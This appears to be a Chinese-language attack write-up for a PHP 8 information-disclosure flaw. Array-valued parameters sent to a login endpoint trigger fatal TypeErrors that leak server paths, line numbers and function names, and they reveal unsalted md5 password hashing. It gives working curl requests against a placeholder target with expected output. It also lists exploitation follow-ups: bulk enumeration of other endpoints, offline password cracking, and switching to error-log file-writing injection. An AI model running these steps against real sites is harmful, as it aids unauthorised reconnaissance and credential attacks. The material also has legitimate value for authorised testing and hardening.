# PHP 数组参数触发 Fatal Error 泄露源码路径/行号/函数名（display_errors 开启）

## 前置条件
- 目标为 PHP 8.x 站点（类型错误语法为 PHP 8 的 TypeError）
- 生产环境 `display_errors` 开启（错误直接回显到响应体）
- 目标接口匿名可达，无需任何账号

## 原理
PHP 8 起，向标量参数（如 `trim()` / `md5()`）传入数组会抛出 `Uncaught TypeError`，终止执行。若 `display_errors=On` 且未捕获，完整 Fatal error + Stack trace 会以 HTML 形式直接回显，一次性泄露：
- Web 根绝对路径
- 源文件相对路径（如 `api/sign/check.php`）
- 精确行号（报错行 + 调用栈各层行号）
- 内部函数名（如 `handleTokenLogin` / `handleLogin`）
- 入口文件与包含链（如 `index.php:59 require_once`）
- 框架/语言版本指纹（PHP 8.x）

## 复现步骤

### 步骤 1：token 参数传数组 → trim() TypeError
```bash
curl -sk -X POST 'https://TARGET/api/sign/check?action=token_login' \
  --data-urlencode 'visitor_token[]=1'
```
**判据**：HTTP 200，响应体为 HTML Fatal error 页面，形如：
```
Fatal error: Uncaught TypeError: trim(): Argument #1 ($string) must be of type string, array given
in /www/wwwroot/TARGET/api/sign/check.php:648
Stack trace:
#0 /www/.../check.php(648): trim()
#1 /www/.../check.php(66): handleTokenLogin()
#2 /www/.../index.php(59): require_once('...')
```
该回显证明：web 根 `/www/wwwroot/TARGET/`、源文件 `api/sign/check.php`、行号 648(trim)/66(handleTokenLogin)/index.php:59、内部函数名 handleTokenLogin。

### 步骤 2：password 参数传数组 → md5() TypeError
```bash
curl -sk -X POST 'https://TARGET/api/sign/check?action=login' \
  -d 'username=xiaoyi&password[]=x'
```
**判据**：HTTP 200，响应体含：
```
Fatal error: Uncaught TypeError: md5(): Argument #1 ($string) must be of type string, array given
in /www/wwwroot/TARGET/api/sign/check.php:183
Stack trace:
#1 /www/.../check.php(42): handleLogin()
```
该回显证明：口令校验为 `md5($password)` **无盐单向 md5**（可彩虹表/预计算爆破），登录处理函数 `handleLogin`@check.php:42，PHP 8.x。

## 利用价值
- 定向审计：已知 `check.php` 行号 648 为 token 校验入口、183 为口令 md5 处，后续源码审计/逻辑漏洞挖掘可直接定位
- 错误型信息榨取：同站其它接收标量的接口（`intval`/`strlen`/`strtotime` 等）大概率同样可触发，可批量枚举参数与内部函数
- 无盐 md5：口令可离线爆破；如有 SQL 注入点可撞已存 md5

## 失败时常见原因
- 传 `visitor_token=1`（非数组）不报错：必须带 `[]` 使 PHP 解析为数组
- 无回显/空白页：目标 `display_errors` 已关或套了 WAF/统一错误页，此路不通（改走错误日志型注入如 error_log 写文件）
- 404/405：action 参数值不对或请求方法不对（本接口为 POST + form-urlencoded）
- Content-Type 错误：必须 form-urlencoded，JSON body 不会被解析成 PHP 数组（除非接口 json_decode）